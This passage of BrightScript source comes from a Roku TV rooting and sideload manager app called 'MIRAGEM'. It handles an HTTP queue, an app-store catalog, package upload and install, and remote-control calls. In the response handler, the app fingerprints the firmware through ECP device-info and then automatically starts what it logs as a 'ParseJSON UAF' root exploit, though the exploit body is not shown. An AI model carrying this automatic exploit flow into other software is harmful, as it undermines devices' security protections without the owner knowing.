    l = LCase(u)
    return (Left(l, 7) = "http://" or Left(l, 8) = "https://")
end function

function absUrl(rel as String, base as String) as String
    if rel = invalid or rel = "" then return ""
    if startsHttp(rel) then return rel
    r = rel
    while Left(r, 1) = "/"
        r = Mid(r, 2)
    end while
    if base = invalid or base = "" then return r
    return trimSlash(base) + "/" + r
end function

function validId(s as String) as Boolean
    if s = invalid or s = "" or Len(s) > 63 then return false
    if s = "." or s = ".." then return false
    for i = 1 to Len(s)
        c = Mid(s, i, 1)
        ok = false
        if c >= "A" and c <= "Z" then ok = true
        if c >= "a" and c <= "z" then ok = true
        if c >= "0" and c <= "9" then ok = true
        if c = "." or c = "_" or c = "-" then ok = true
        if not ok then return false
    end for
    return true
end function

function fmtSize(bytes as Integer) as String
    if bytes <= 0 then return ""
    if bytes >= 1048576 then
        tenths = Int(bytes / 104857.6)
        ip = Int(tenths / 10)
        fp = tenths - ip * 10
        return Str(ip).Trim() + "." + Str(fp).Trim() + " MB (" + Str(bytes).Trim() + " B)"
    end if
    if bytes >= 1024 then
        tenths = Int(bytes / 102.4)
        ip = Int(tenths / 10)
        fp = tenths - ip * 10
        return Str(ip).Trim() + "." + Str(fp).Trim() + " KB (" + Str(bytes).Trim() + " B)"
    end if
    return Str(bytes).Trim() + " B"
end function

function firstStr(o as Object, keys as Object) as String
    if o = invalid or type(o) <> "roAssociativeArray" then return ""
    for each k in keys
        if o.DoesExist(k) then
            v = o[k]
            if v <> invalid then
                t = type(v)
                if t = "String" or t = "roString" then
                    if v <> "" then return v
                else if t = "Integer" or t = "LongInteger" then
                    return Str(v).Trim()
                end if
            end if
        end if
    end for
    return ""
end function

function isFlagFalse(o as Object, k as String) as Boolean
    if o = invalid or type(o) <> "roAssociativeArray" then return false
    if not o.DoesExist(k) then return false
    v = o[k]
    if v = false or v = 0 then return true
    if type(v) = "String" and LCase(v) = "false" then return true
    return false
end function

function clip(s as String, n as Integer) as String
    if s = invalid then return ""
    if Len(s) <= n then return s
    return Left(s, n) + "…"
end function

function tailText(s as String, n as Integer) as String
    if s = invalid then return ""
    if Len(s) <= n then return s
    return "…" + Right(s, n)
end function

function fmtUptime(sec as Integer) as String
    s = Int(sec)
    if s <= 0 then return "—"
    d = Int(s / 86400)
    h = Int((s mod 86400) / 3600)
    mi = Int((s mod 3600) / 60)
    out = ""
    if d > 0 then out = out + Str(d).Trim() + "d "
    if h > 0 or d > 0 then out = out + Str(h).Trim() + "h "
    out = out + Str(mi).Trim() + "min"
    return out
end function

function fmtMB(kb as Integer) as String
    mb = Int(kb / 1024)
    return Str(mb).Trim() + " MB"
end function

function b64Encode(s as String) as String
    ba = CreateObject("roByteArray")
    ba.FromAsciiString(s)
    return ba.ToBase64String()
end function

function urlEncode(s as String) as String
    out = ""
    ba = CreateObject("roByteArray")
    ba.FromAsciiString(s)
    for i = 0 to ba.Count() - 1
        b = ba[i]
        if b < 0 then b = b + 256
        ok = false
        if b >= 48 and b <= 57 then ok = true
        if b >= 65 and b <= 90 then ok = true
        if b >= 97 and b <= 122 then ok = true
        if b = 45 or b = 46 or b = 95 or b = 126 then ok = true
        if ok then
            out = out + Chr(b)
        else
            h = UCase(StrI(b, 16))
            if Len(h) < 2 then h = "0" + h
            out = out + "%" + h
        end if
    end for
    return out
end function

function getTvIp() as String
    ip = ""
    di = CreateObject("roDeviceInfo")
    if di <> invalid then
        addrs = di.GetIPAddrs()
        if addrs <> invalid then
            for each k in addrs
                v = addrs[k]
                if ip = "" and v <> invalid and v <> "127.0.0.1" and Instr(1, v, ":") = 0 then
                    ip = v
                end if
            end for
        end if
    end if
    if ip = "" then ip = hostOf(m.manager)
    return ip
end function

' ---------------------------------------------------------------- http queue

function addCacheBust(url as String) as String
    ts = Str(CreateObject("roDateTime").AsSeconds()).Trim()
    if Instr(1, url, "?") > 0 then return url + "&_=" + ts
    return url + "?_=" + ts
end function

function isManagerTag(tag as String) as Boolean
    if tag = "status" or tag = "sysinfo" or tag = "diag" or tag = "logs" then return true
    if tag = "remote" or tag = "storelocal" or tag = "storerepos" then return true
    if tag = "apps" or tag = "slots" or tag = "reapply" then return true
    if tag = "storeupload" or tag = "storeinstall" or tag = "storeremove" then return true
    if tag = "rootstatus" or tag = "rootaction" then return true
    return false
end function

sub queueReq(url as String, method as String, body as String, tag as String, extra)
    if url = invalid or url = "" then return
    if UCase(method) = "GET" then url = addCacheBust(url)
    op = "http"
    filePath = ""
    contentType = ""
    timeoutSec = 14
    if extra <> invalid and type(extra) = "roAssociativeArray" then
        if getStr(extra, "op") <> "" then op = getStr(extra, "op")
        if getStr(extra, "filePath") <> "" then filePath = getStr(extra, "filePath")
        if getStr(extra, "contentType") <> "" then contentType = getStr(extra, "contentType")
        if getInt(extra, "timeout") > 0 then timeoutSec = getInt(extra, "timeout")
    end if
    m.reqSeq = m.reqSeq + 1
    req = {
        id: Str(m.reqSeq).Trim(),
        url: url,
        method: UCase(method),
        body: body,
        tag: tag,
        extra: extra,
        op: op,
        filePath: filePath,
        contentType: contentType,
        timeout: timeoutSec
    }
    m.reqQueue.Push(req)
    pumpQueue()
end sub

sub pumpQueue()
    if m.reqPending then return
    if m.pumpTicks > 0 then return
    if m.reqQueue.Count() = 0 then return
    req = m.reqQueue.Shift()
    m.reqPending = true
    m.curReq = req
    m.task.reqId = req.id
    m.task.url = req.url
    m.task.method = req.method
    m.task.body = req.body
    m.task.op = req.op
    m.task.filePath = req.filePath
    m.task.contentType = req.contentType
    m.task.timeoutSec = req.timeout
    m.reqStartedAt = CreateObject("roDateTime").AsSeconds()
    m.task.control = "RUN"
end sub

sub onTaskPayload()
    handleTaskResult()
end sub

sub handleTaskResult()
    if not m.reqPending then return
    req = m.curReq
    if req = invalid then return
    res = m.task.payload
    if res = invalid then return
    if res.reqId <> req.id then return
    m.reqPending = false
    m.curReq = invalid
    m.pumpTicks = 3
    processResponse(req, res)
end sub

sub onClockTick()
    updateHeader()
end sub

sub onPollTick()
    if m.toastTicks > 0 then
        m.toastTicks = m.toastTicks - 1
        if m.toastTicks = 0 then hideToast()
    end if
    if m.mode = "installer" then
        if m.installer.stage = "running" and m.installer.phase = "wait_root" then
            installerWaitTick()
        else if m.installer.stage = "checking" then
            if not m.ecpPending then queueRootCheck()
        else if m.installer.stage <> "running" then
            m.rootPollTicks = m.rootPollTicks + 1
            if m.rootPollTicks >= 6 then
                m.rootPollTicks = 0
                queueRootCheck()
            end if
        end if
    end if
    if m.reqPending then
        sec = CreateObject("roDateTime").AsSeconds()
        req = m.curReq
        limit = 16
        if req <> invalid then
            tmo = getInt(req, "timeout")
            if tmo > 0 then limit = tmo + 2
        end if
        if sec - m.reqStartedAt > limit then
            req = m.curReq
            if req <> invalid then
                m.reqPending = false
                m.curReq = invalid
                m.pumpTicks = 3
                res = { reqId: req.id, ok: false, status: 0, body: "", error: "timeout (app)", url: req.url }
                processResponse(req, res)
            end if
        end if
    else
        handleTaskResult()
    end if
    if m.rpTaskBusy then
        rpSec = CreateObject("roDateTime").AsSeconds()
        if rpSec - m.rpTaskStartedAt > m.rpTaskTimeout + 2 then
            m.rpTask.control = "STOP"
            m.rpTaskBusy = false
            rres = { reqId: m.rpTaskReqId, ok: false, status: 0, body: "", error: "timeout (app)", url: m.rpTask.url }
            handleRpDispatch(m.rpTaskTag, m.rpTaskAction, rres)
        end if
    end if
    if m.pumpTicks > 0 then
        m.pumpTicks = m.pumpTicks - 1
        if m.pumpTicks = 0 then pumpQueue()
    end if
end sub

sub processResponse(req as Object, res as Object)
    tag = req.tag
    if tag = "rootcheck" then
        m.rootCheckPending = false
        rootOk = false
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and jsonFlag(j, "root") then rootOk = true
        end if
        if rootOk or m.installer.stage = "checking" then print "MIRAGEM: rootcheck ok="; rootOk; " stage="; m.installer.stage
        if rootOk and not m.debugForceInstaller then
            enterManagerMode()
        else
            if m.installer.stage = "checking" and m.autoApplyRoot and not m.autoRootStarted then
                if m.installer.ecpInfo = invalid and not m.ecpPending and not m.autoRootWaitEcp then
                    ' busca ECP pelo IP da TV antes de qualquer alvo estatico/GhostLock
                    m.autoRootWaitEcp = true
                    m.ecpPending = true
                    ecpUrl = "http://" + m.tvIp + ":8060/query/device-info"
                    print "MIRAGEM: autoApplyRoot aguardando ECP device-info "; ecpUrl
                    queueReq(ecpUrl, "GET", "", "ecpdevinfo", invalid)
                    return
                end if
                m.autoRootStarted = true
                m.autoRootWaitEcp = false
                print "MIRAGEM: autoApplyRoot ativo; iniciando ParseJSON UAF automaticamente"
                startParseJsonInstall()
                return
            end if
            if m.installer.stage = "checking" and not m.ecpPending then
                ' ECP device-info pelo IP da TV na LAN (127.0.0.1 deu 404); 403/offline nao bloqueia
                m.ecpPending = true
                ecpUrl = "http://" + m.tvIp + ":8060/query/device-info"
                print "MIRAGEM: ECP device-info GET "; ecpUrl; " (tvIp="; m.tvIp; ")"
                queueReq(ecpUrl, "GET", "", "ecpdevinfo", invalid)
            else if m.installer.stage = "checking" then
                m.installer.stage = "menu"
                renderInstallerView()
                updateFocusVisual()
            end if
        end if
        return
    end if
    if tag = "ecpdevinfo" then
        m.ecpPending = false
        if res.ok and res.body <> "" then
            body = res.body
            e = {}
            e["software-version"] = xmlValue(body, "software-version")
            e["software-build"] = xmlValue(body, "software-build")
            e["build-number"] = xmlValue(body, "build-number")
            e["model-number"] = xmlValue(body, "model-number")
            e["model-name"] = xmlValue(body, "model-name")
            e["friendly-model-name"] = xmlValue(body, "friendly-model-name")
            e["vendor-name"] = xmlValue(body, "vendor-name")
            e["friendly-device-name"] = xmlValue(body, "friendly-device-name")
            e["hardware"] = xmlValue(body, "hardware")
            if e["hardware"] = "" then e["hardware"] = xmlValue(body, "hardware-id")
            if e["hardware"] = "" then e["hardware"] = xmlValue(body, "hw-id")
            m.installer.ecpInfo = e
            print "MIRAGEM: ECP raw sw-version='"; e["software-version"]; "' sw-build='"; e["software-build"]
            print "MIRAGEM: ECP raw build-number='"; e["build-number"]; "' model-number='"; e["model-number"]; "' model-name='"; e["model-name"]; "' friendly-model-name='"; e["friendly-model-name"]; "' vendor='"; e["vendor-name"]; "' hardware='"; e["hardware"]
        else
            print "MIRAGEM: ECP device-info indisponivel status="; res.status; " err="; res.error
        end if
        if m.autoRootWaitEcp and m.installer.stage = "checking" then
            m.autoRootWaitEcp = false
            m.autoRootStarted = true
            print "MIRAGEM: autoApplyRoot apos ECP device-info; iniciando ParseJSON UAF"
            startParseJsonInstall()
            return
        end if
        if m.installer.stage = "checking" then
            m.installer.stage = "menu"
            renderInstallerView()
            updateFocusVisual()
        end if
        return
    end if
    if isManagerTag(tag) then
        if res.status > 0 then
            m.statusOnline = true
        else
            m.statusOnline = false
        end if
    end if

    if tag = "status" then
        m.statusLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.statusData = j
                m.statusOnline = true
            end if
        else
            m.statusData = invalid
            if res.status <= 0 then m.statusOnline = false
        end if
        print "MIRAGEM: manager status ok="; res.ok; " online="; m.statusOnline; " root="; jsonFlag(m.statusData, "root")

    else if tag = "sysinfo" then
        m.sysLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then m.sysinfo = j
        end if

    else if tag = "diag" then
        m.diagLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.diag = j
                m.diagError = ""
            else
                m.diagError = "JSON invalido"
            end if
        else
            m.diag = invalid
            m.diagError = res.error
        end if

    else if tag = "logs" then
        m.logsLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.logs = j
                m.logsError = ""
            else
                m.logsError = "JSON invalido"
            end if
        else
            m.logs = invalid
            m.logsError = res.error
        end if

    else if tag = "store" then
        ex = req.extra
        base = ""
        repoUrl = req.url
        repoName = ""
        primary = false
        if ex <> invalid then
            base = getStr(ex, "base")
            repoUrl = getStr(ex, "repoUrl")
            repoName = getStr(ex, "repoName")
            primary = jsonFlag(ex, "primary")
        end if
        if base = "" then base = dirOf(repoUrl)
        if repoName = "" then repoName = hostOf(repoUrl)
        if res.ok then
            j = parseJson(res.body)
            okCat = false
            if j <> invalid then okCat = ingestCatalog(j, base, repoName, repoUrl, primary)
            if okCat then
                print "MIRAGEM: store catalog ok repo="; repoUrl; " apps="; m.storeCatalog.Count(); " primary="; primary
                if primary then
                    m.storeBase = base
                    m.primaryStoreDone = true
                    m.catalogLoading = false
                    m.storeLoaded = true
                    m.storeFallback = false
                end if
            else
                print "MIRAGEM: store catalog invalid repo="; repoUrl
                if primary then
                    m.primaryStoreDone = true
                    m.catalogLoading = false
                    m.storeError = "JSON invalido"
                    maybeApplyLocalFallback()
                end if
            end if
        else
            print "MIRAGEM: store catalog fail repo="; repoUrl; " err="; res.error
            if primary then
                m.primaryStoreDone = true
                m.catalogLoading = false
                m.storeError = res.error
                maybeApplyLocalFallback()
            end if
        end if

    else if tag = "storelocal" then
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then m.localStoreData = j else m.localStoreData = invalid
        else
            m.localStoreData = invalid
        end if
        m.localStoreReady = true
        maybeApplyLocalFallback()
        print "MIRAGEM: store local ok="; res.ok

    else if tag = "storerepos" then
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and j.repos <> invalid then
                m.storeRepos = j.repos
                for each r in m.storeRepos
                    if jsonFlag(r, "enabled") then
                        u = getStr(r, "url")
                        if startsHttp(u) and not m.repoFetched.DoesExist(u) then
                            m.repoFetched[u] = true
                            rn = getStr(r, "name")
                            if rn = "" then rn = hostOf(u)
                            print "MIRAGEM: store repo "; u
                            queueReq(u, "GET", "", "store", {
                                base: dirOf(u), repoUrl: u, repoName: rn, primary: false, timeout: 20
                            })
                        end if
                    end if
                end for
            end if
        end if

    else if tag = "apps" then
        m.appsLoading = false
        m.appsLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                if j.DoesExist("helper") and isFlagFalse(j, "helper") then
                    m.appHelper = false
                else
                    m.appHelper = true
                end if
                m.appMsg = getStr(j, "msg")
                st = j.status
                if type(st) = "String" then st = parseJson(st)
                if st <> invalid then parseInstalledFromStatus(st)
                if j.slots <> invalid then
                    sl = parseSlots(j.slots)
                    if sl.Count() > 0 then m.appSlots = sl
                end if
                if st <> invalid and type(st) = "roAssociativeArray" and st.slots <> invalid and m.appSlots.Count() = 0 then
                    sl = parseSlots(st.slots)
                    if sl.Count() > 0 then m.appSlots = sl
                end if
                m.appError = ""
                print "MIRAGEM: apps installed="; installedCount(); " slots="; m.appSlots.Count(); " helper="; m.appHelper
            else
                m.appError = "JSON invalido"
                m.appHelper = false
                print "MIRAGEM: apps JSON invalido"
            end if
        else
            m.appError = res.error
            print "MIRAGEM: apps fail err="; res.error
        end if
        if m.appSlots.Count() > 0 then m.slotsLoaded = true
        if m.appSlots.Count() = 0 and not m.slotsLoading then loadSlots(false)

    else if tag = "slots" then
        m.slotsLoading = false
        m.slotsLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                sl = parseSlots(j.slots)
                m.appSlots = sl
                print "MIRAGEM: slots="; m.appSlots.Count()
            end if
        end if

    else if tag = "storedl" then
        ex = req.extra
        app = invalid
        slot = ""
        id = ""
        name = ""
        tmp = ""
        if ex <> invalid then
            app = ex.app
            slot = getStr(ex, "slot")
            id = getStr(ex, "id")
            name = getStr(ex, "name")
            tmp = getStr(ex, "filePath")
        end if
        if res.ok then
            print "MIRAGEM: store pkg downloaded id="; id; " status="; res.status
            m.storeOpMsg = T("store_msg_uploading") + " " + name
            showToast(m.storeOpMsg)
            queueReq(m.manager + "/api/store/package/" + urlEncode(id), "POST", "", "storeupload", {
                op: "postfile", filePath: tmp, contentType: "text/plain", timeout: 120,
                app: app, slot: slot, id: id, name: name, filePath: tmp
            })
        else
            perr = res.error
            print "MIRAGEM: store pkg download fail id="; id; " err="; perr
            m.storeOpPkgErr = perr
            m.storeOpMsg = T("store_msg_fallback") + " " + name
            showToast(m.storeOpMsg)
            queueStoreInstallApi(app, slot)
        end if

    else if tag = "storeupload" then
        ex = req.extra
        app = invalid
        slot = ""
        id = ""
        name = ""
        tmp = ""
        if ex <> invalid then
            app = ex.app
            slot = getStr(ex, "slot")
            id = getStr(ex, "id")
            name = getStr(ex, "name")
            tmp = getStr(ex, "filePath")
        end if
        cleanupStoreTemp(tmp)
        upOk = false
        upErr = ""
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and j.DoesExist("ok") and jsonFlag(j, "ok") then
                upOk = true
                print "MIRAGEM: store pkg uploaded id="; id; " bytes="; getInt(j, "bytes")
            else if j <> invalid then
                upErr = firstStr(j, ["msg", "error"])
                if upErr = "" then upErr = clip(res.body, 300)
            else
                upErr = "JSON invalido"
            end if
        else
            upErr = res.error
            if res.body <> "" then upErr = upErr + " " + clip(res.body, 300)
        end if
        if upOk then
            m.storeOpPkgErr = ""
            queueStoreInstallApi(app, slot)
        else
            print "MIRAGEM: store pkg upload fail id="; id; " err="; upErr
            m.storeOpPkgErr = "upload " + upErr
            m.storeOpMsg = T("store_msg_fallback") + " " + name
            showToast(m.storeOpMsg)
            queueStoreInstallApi(app, slot)
        end if

    else if tag = "storeinstall" then
        finishStoreAction("install", res, req.extra)

    else if tag = "storeremove" then
        finishStoreAction("remove", res, req.extra)

    else if tag = "rootstatus" or tag = "rootaction" then
        act = ""
        if req.extra <> invalid then act = getStr(req.extra, "action")
        handleRootPersistResult(tag, act, res)

    else if tag = "reapply" then
        m.reapplyPending = false
        rok = false
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then rok = jsonFlag(j, "ok")
        end if
        print "MIRAGEM: apps reapply ok="; rok; " status="; res.status; " body="; clip(res.body, 400)
        if rok then
            m.appsLoaded = false
            m.appsLoading = false
            m.slotsLoaded = false
            m.slotsLoading = false
            showToast(T("toast_refresh"))
            if m.view = "store" and not m.storeBusy then loadApps(false)
        else
            emsg = res.error
            if emsg = "" and res.body <> "" then emsg = clip(res.body, 300)
            if emsg = "" then emsg = T("reapply_fail")
            showModal(T("reapply_fail"), emsg, T("modal_hint"))
        end if

    else if tag = "remote" then
        act = ""
        if req.extra <> invalid then act = getStr(req.extra, "action")
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and jsonFlag(j, "ok") then
                out = getStr(j, "output")
                if act = "query" then
                    if out = "" then out = "(vazio)"
                    showModal(T("ctrl_query_title"), tailText(out, 3000), T("modal_hint"))
                else if act = "launch" then
                    id = getStr(req.extra, "id")
                    showToast(T("toast_launch") + id + "…")
                else
                    showToast(T("toast_sent"))
                end if
            else
                msg = ""
                if j <> invalid then
                    msg = getStr(j, "output")
                    if msg = "" then msg = getStr(j, "msg")
                end if
                if msg = "" then msg = res.error
                if msg = "" then msg = res.body
                showModal(T("ctrl_fail"), clip(msg, 2000), T("modal_hint"))
            end if
        else
            msg = res.error
            if res.body <> "" then msg = msg + Chr(10) + clip(res.body, 1200)
            showModal(T("ctrl_fail"), msg, T("modal_hint"))
        end if
    end if

    refreshView()
end sub

' ---------------------------------------------------------------- loaders / loja

function subst(s as String, token as String, val as String) as String
    r = s
    p = Instr(1, r, token)
    guard = 0
    while p > 0 and guard < 16
        guard = guard + 1
        r = Left(r, p - 1) + val + Mid(r, p + Len(token))
        p = Instr(p + Len(val), r, token)
    end while
    return r
end function

function decodeUnicode(s as String) as String
    if s = invalid or s = "" then return ""
    if Instr(1, s, "\u") = 0 then return s
    out = ""
    i = 1
    n = Len(s)
    while i <= n
        if i + 5 <= n and Mid(s, i, 2) = "\u" then
            code = hexToInt(Mid(s, i + 2, 4))
            if code > 0 then
                out = out + Chr(code)
                i = i + 6
            else
                out = out + Mid(s, i, 1)
                i = i + 1
            end if
        else
            out = out + Mid(s, i, 1)
            i = i + 1
        end if
    end while
    return out
end function

sub resetCatalogState()
    m.storeLoaded = false
    m.storeOnline = false
    m.storeError = ""
    m.storeData = invalid
    m.storeCatalog = []
    m.catalogSeen = {}
    m.storeMeta = invalid
    m.storeRepos = []
    m.repoFetched = {}
    m.catalogLoading = false
    m.catalogStarted = false
    m.primaryStoreDone = false
    m.localStoreData = invalid
    m.localStoreReady = false
    m.storeFallback = false
end sub

sub loadCatalog(force as Boolean)
    if force then resetCatalogState()
    if m.catalogStarted then return
    m.catalogStarted = true
    m.catalogLoading = true
    base = dirOf(m.storeUrl)
    m.repoFetched[m.storeUrl] = true
    print "MIRAGEM: load store catalog "; m.storeUrl
    queueReq(m.storeUrl, "GET", "", "store", {
        base: base, repoUrl: m.storeUrl, repoName: "Miragem Apps", primary: true, timeout: 20
    })
    queueReq(m.manager + "/api/store/repos", "GET", "", "storerepos", invalid)
    queueReq(m.manager + "/api/store", "GET", "", "storelocal", invalid)
end sub

function copyCatalogApp(src as Object, base as String, repoName as String, repoUrl as String) as Object
    id = getStr(src, "id")
    if not validId(id) then return invalid
    o = {}
    fields = ["name", "title", "subtitle", "description", "warning", "version", "kind", "package", "url", "md5", "target", "target_hint", "entry", "author"]
    for each f in fields
        o[f] = decodeUnicode(getStr(src, f))
    end for
    o["id"] = id
    if o["name"] = "" then
        if o["title"] <> "" then
            o["name"] = o["title"]
        else
            o["name"] = id
        end if
    end if
    o["size"] = getInt(src, "size")
    o["experimental"] = jsonFlag(src, "experimental")
    o["requires_root"] = jsonFlag(src, "requires_root")
    o["_repoName"] = repoName
    o["_repoUrl"] = repoUrl
    o["_base"] = base
    rel = o["url"]
    if rel = "" and o["package"] <> "" then rel = "packages/" + o["package"]
    o["_pkgUrl"] = absUrl(rel, base)
    return o
end function

function ingestCatalog(j as Object, base as String, repoName as String, repoUrl as String, primary as Boolean) as Boolean
    if j = invalid then return false
    apps = invalid
    if type(j) = "roArray" then
        apps = j
    else if type(j) = "roAssociativeArray" then
        if not j.DoesExist("apps") then return false
        apps = j.apps
        if primary or m.storeMeta = invalid then
            m.storeMeta = { name: decodeUnicode(getStr(j, "name")), description: decodeUnicode(getStr(j, "description")), updated: getStr(j, "updated") }
        end if
        m.storeData = j
    else
        return false
    end if
    if apps = invalid or type(apps) <> "roArray" then return false
    added = 0
    for each raw in apps
        if type(raw) = "roAssociativeArray" then
            app = copyCatalogApp(raw, base, repoName, repoUrl)
            if app <> invalid then
                aid = getStr(app, "id")
                if not m.catalogSeen.DoesExist(aid) then
                    m.catalogSeen[aid] = true
                    m.storeCatalog.Push(app)
                    added = added + 1
                end if
            end if
        end if
    end for
    print "MIRAGEM: catalog ingest repo="; repoUrl; " added="; added; " total="; m.storeCatalog.Count()
    m.storeOnline = true
    m.storeLoaded = true
    if m.storeError <> "" and primary then m.storeError = ""
    return true
end function

sub maybeApplyLocalFallback()
    if m.storeCatalog.Count() > 0 then return
    if not m.primaryStoreDone then return
    if not m.localStoreReady then return
    if m.localStoreData <> invalid then
        if ingestCatalog(m.localStoreData, dirOf(m.storeUrl), "Miragem Apps (local)", m.storeUrl, false) then
            m.storeFallback = true
            print "MIRAGEM: store fallback local apps="; m.storeCatalog.Count()
        end if
    end if
    if m.storeCatalog.Count() = 0 then
        m.storeLoaded = true
        if m.storeError = "" then m.storeError = "catalogo indisponivel"
    end if
end sub

sub loadHome(force as Boolean)
    if force or not m.statusLoaded then
        m.statusLoaded = true
        queueReq(m.manager + "/api/status", "GET", "", "status", invalid)
    end if
    if force or not m.sysLoaded then
        m.sysLoaded = true
        queueReq(m.manager + "/api/sysinfo", "GET", "", "sysinfo", invalid)
    end if
    loadCatalog(false)
    if force then showToast(T("toast_refresh"))
end sub

sub loadStore(force as Boolean)
    if force then
        m.storeMode = "list"
        m.slotApp = invalid
        m.storeFeedback = ""
        loadCatalog(true)
        loadApps(true)
        showToast(T("toast_refresh"))
        return
    end if
    loadCatalog(false)
    loadApps(false)
end sub

sub loadApps(force as Boolean)
    if force then
        m.appsLoaded = false
        m.appsLoading = false
        m.slotsLoaded = false
        m.slotsLoading = false
        m.appSlots = []
    end if
    if m.appsLoading or m.appsLoaded then return
    m.appsLoading = true
    queueReq(m.manager + "/api/apps", "GET", "", "apps", { timeout: 70 })
end sub

sub loadSlots(force as Boolean)
    if force then
        m.slotsLoaded = false
        m.slotsLoading = false
    end if
    if m.slotsLoading then return
    if m.slotsLoaded and not force then return
    m.slotsLoading = true
    queueReq(m.manager + "/api/apps/slots", "GET", "", "slots", { timeout: 40 })
end sub

sub loadSystem(force as Boolean)
    if force then
        m.sysLoaded = false
        m.diagLoaded = false
        showToast(T("toast_refresh"))
    end if
    if not m.sysLoaded then
        m.sysLoaded = true
        queueReq(m.manager + "/api/sysinfo", "GET", "", "sysinfo", invalid)
    end if
    if not m.diagLoaded then
        m.diagLoaded = true
        queueReq(m.manager + "/api/diag", "GET", "", "diag", invalid)
    end if
end sub

sub loadLogs(force as Boolean)
    if force then
        m.logsLoaded = false
        showToast(T("toast_refresh"))
    end if
    if not m.logsLoaded then
        m.logsLoaded = true
        queueReq(m.manager + "/api/logs", "GET", "", "logs", invalid)
    end if
end sub

sub sendRemote(action as String, key as String, appId as String, path as String)
    form = "action=" + urlEncode(action)
    if key <> "" then form = form + "&key=" + urlEncode(key)
    if appId <> "" then form = form + "&id=" + urlEncode(appId)
    if path <> "" then form = form + "&path=" + urlEncode(path)
    queueReq(m.manager + "/api/remote", "POST", form, "remote", {
        action: action, key: key, id: appId, path: path
    })
end sub

sub copyInstalledArray(arr as Object, into as Object)
    for each it in arr
        if type(it) = "String" then
            if it <> "" then into[it] = { id: it }
        else if type(it) = "roAssociativeArray" then
            if not isFlagFalse(it, "installed") and not isFlagFalse(it, "enabled") then
                iid = firstStr(it, ["id", "app_id", "app", "package", "name", "slot"])
                if iid <> "" then
                    info = {}
                    keys = ["id", "app_id", "name", "title", "version", "kind", "slot", "source_slot", "runtime_id", "target", "plugin", "base", "package", "path", "md5", "installed", "enabled", "live", "hidden", "installed_at"]
                    for each k in keys
                        if it.DoesExist(k) then info[k] = it[k]
                    end for
                    info["id"] = iid
                    into[iid] = info
                end if
            end if
        end if
    end for
end sub

sub copyInstalledMap(map as Object, into as Object)
    for each id in map
        v = map[id]
        if v = false or v = invalid then
            ' ignora
        else if v = true or type(v) = "String" or type(v) = "Integer" or type(v) = "roString" then
            into[id] = { id: id }
        else if type(v) = "roAssociativeArray" then
            if not isFlagFalse(v, "installed") and not isFlagFalse(v, "enabled") then
                info = {}
                keys = ["id", "app_id", "name", "title", "version", "kind", "slot", "source_slot", "runtime_id", "target", "plugin", "base", "package", "path", "md5", "installed", "enabled", "live", "hidden", "installed_at"]
                for each k in keys
                    if v.DoesExist(k) then info[k] = v[k]
                end for
                iid = firstStr(info, ["id", "app_id", "app"])
                if iid = "" then iid = id
                info["id"] = iid
                into[id] = info
            end if
        end if
    end for
end sub

sub parseInstalledFromStatus(status as Object)
    m.installed = {}
    if status = invalid or type(status) <> "roAssociativeArray" then return
    keys = ["installed", "installed_apps", "custom", "custom_apps", "enabled", "apps"]
    found = false
    for each k in keys
        if not found and status.DoesExist(k) then
            v = status[k]
            if type(v) = "roArray" then
                copyInstalledArray(v, m.installed)
                found = true
            else if type(v) = "roAssociativeArray" then
                copyInstalledMap(v, m.installed)
                found = true
            end if
        end if
    end for
end sub

sub collectSlot(it as Object, out as Object, seen as Object)
    if it = invalid then return
    if type(it) = "String" then
        if validId(it) and not seen.DoesExist(it) then
            seen[it] = true
            out.Push({ value: it, title: it, label: it, kind: "", hidden: false, safe: false, recommended: false, ndk: false, protected: false, used_by: "" })
        end if
        return
    end if
    if type(it) <> "roAssociativeArray" then return
    id = firstStr(it, ["id", "value", "slot", "plugin"])
    if not validId(id) then return
    if seen.DoesExist(id) then return
    seen[id] = true
    title = decodeUnicode(firstStr(it, ["name", "title", "label", "description"]))
    if title = "" then title = id
    out.Push({
        value: id, title: title, label: title,
        kind: getStr(it, "kind"),
        hidden: jsonFlag(it, "hidden"),
        safe: jsonFlag(it, "safe"),
        recommended: jsonFlag(it, "recommended"),
        ndk: jsonFlag(it, "ndk"),
        protected: jsonFlag(it, "protected"),
        used_by: firstStr(it, ["used_by"])
    })
end sub

sub collectSlots(x as Object, out as Object, seen as Object)
    if x = invalid then return
    t = type(x)
    if t = "String" then
        s = TrimStr(x)
        if s = "" then return
        if Left(s, 1) = "[" or Left(s, 1) = "{" then
            j = parseJson(s)
            if j <> invalid then collectSlots(j, out, seen)
        end if
        return
    end if
    if t = "roArray" then
        for each it in x
            if type(it) = "roAssociativeArray" and it.DoesExist("slots") then
                collectSlots(it.slots, out, seen)
            else
                collectSlot(it, out, seen)
            end if
        end for
        return
    end if
    if t = "roAssociativeArray" then
        if x.DoesExist("slots") then
            collectSlots(x.slots, out, seen)
            return
        end if
        collectSlot(x, out, seen)
    end if
end sub

function parseSlots(x as Object) as Object
    out = []
    seen = {}
    collectSlots(x, out, seen)
    return out
end function

function findCatalogApp(id as String) as Object
    for each app in m.storeCatalog
        if getStr(app, "id") = id then return app
    end for
    return invalid
end function

function resolveStoreApp(id as String) as Object
    app = findCatalogApp(id)
    if app <> invalid then return app
    if m.installed.DoesExist(id) then
        inf = m.installed[id]
        nm = decodeUnicode(firstStr(inf, ["name", "title"]))
        if nm = "" then nm = id
        return {
            id: id, name: nm, title: nm,
            subtitle: "", description: "", warning: "", version: getStr(inf, "version"),
            kind: getStr(inf, "kind"), package: getStr(inf, "package"), url: "",
            size: 0, md5: getStr(inf, "md5"), target: "", target_hint: "", entry: "", author: "",
            experimental: false, requires_root: false,
            _repoName: "", _repoUrl: "", _base: "", _pkgUrl: ""
        }
    end if
    return invalid
end function

sub cleanupStoreTemp(path as String)
    if path = invalid or path = "" then return
    fs = CreateObject("roFileSystem")
    if fs <> invalid then
        fs.Delete(path)
    end if
end sub

sub queueStoreInstallApi(app as Object, slot as String)
